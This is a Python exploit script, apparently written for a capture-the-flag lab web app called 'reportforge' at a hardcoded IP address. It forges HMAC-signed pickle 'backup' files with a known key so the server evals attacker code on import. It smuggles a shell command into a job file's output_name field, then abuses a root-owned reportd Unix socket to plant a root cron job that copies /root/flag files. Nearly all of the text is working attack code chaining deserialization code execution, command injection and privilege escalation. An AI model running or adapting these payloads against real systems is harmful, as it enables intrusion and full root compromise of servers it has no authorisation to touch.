#!/usr/bin/env python3
"""reportd: protocol = "1001|WRITE|<path>|<data>" (atoi(cmd)==1001, strcmp(cmd2,"WRITE")).
Use analyst (group root, socket is root:analyst 0660) to write root files."""
import subprocess, os, pickle, base64, hmac, hashlib, time, re

B = "http://3.111.13.29:42735"
J = "/tmp/rfD.jar"
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

def sh(args, out=None):
    cmd = ["curl", "-s", "-m", "60", "-b", J, "-c", J] + args
    if out:
        cmd += ["-o", out, "-w", "%{http_code}"]
    return subprocess.run(cmd, capture_output=True).stdout.decode(errors="replace").strip()

def payload(expr, path):
    class E:
        def __reduce__(self):
            return (eval, (expr,))
    raw = pickle.dumps(E())
    sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
    open(path + ".bin", "wb").write((sig + "." + base64.b64encode(raw).decode()).encode())
    return path + ".bin"

if os.path.exists(J):
    os.unlink(J)
sh(["-X", "POST", "-d", "username=zzA&password=zzA", f"{B}/login"], "/tmp/Dl")

# Ask reportd to write our key into root's authorized_keys / cron etc.
PROBE = r'''#!/bin/sh
OUT=/var/spool/reportforge/s2.out
{
echo "== ID"; id
echo "== SOCK SEND"
python3 - <<'PY'
import socket
def send(msg, tag):
    try:
        s=socket.socket(socket.AF_UNIX); s.settimeout(4); s.connect('/run/reportd.sock')
        s.sendall(msg); 
        try: r=s.recv(4096)
        except Exception as e: r=b'<recv '+str(e).encode()+b'>'
        print(tag,'=>',repr(r)); s.close()
    except Exception as e: print(tag,'CONN',e)
send(b"1001|WRITE|/tmp/rdprobe.txt|hello-from-analyst\n", "write /tmp/rdprobe.txt")
send(b"1001|WRITE|/etc/cron.d/rfroot|* * * * * root /bin/sh -c 'cat /root/flag* > /var/spool/reportforge/rootflag.txt; chmod 666 /var/spool/reportforge/rootflag.txt'\n", "write cron")
PY
echo "== CHECK"; cat /tmp/rdprobe.txt 2>&1; ls -la /etc/cron.d/rfroot 2>&1
echo "== ROOTFILES"; ls -la /root 2>&1; cat /root/flag* /root/root.txt /root/*.txt 2>&1
} > $OUT 2>&1
chmod 666 $OUT
'''
JOB = "report_id: 1\noutput_name: q; sh /var/spool/reportforge/s2.sh > /var/spool/reportforge/s2.out 2>&1; #\n"
expr = ("{'title':'s2','body':(__import__('builtins').open('/var/spool/reportforge/s2.sh','w').write(%r),"
        "__import__('builtins').open('/var/spool/reportforge/s2.job','w').write(%r),'ok')[2],'tags':''}") % (PROBE, JOB)
print("stage1:", sh(["-X", "POST", "-F", f"backup=@{payload(expr,'/tmp/wD')}", f"{B}/report/import"], "/tmp/Da"))
print("wait 75s")
time.sleep(75)

expr2 = ("{'title':'s2read','body':(__import__('builtins').open('/var/spool/reportforge/s2.out').read()"
         " if __import__('os').path.exists('/var/spool/reportforge/s2.out') else 'MISSING'),'tags':''}")
print("stage2:", sh(["-X", "POST", "-F", f"backup=@{payload(expr2,'/tmp/rD')}", f"{B}/report/import"], "/tmp/Db"))
sh([f"{B}/"], "/tmp/Dd")
ids = re.findall(r'href="/report/(\d+)"[^>]*>\s*s2read', open("/tmp/Dd","rb").read().decode("utf-8","replace"))
print("rid", ids[:2])
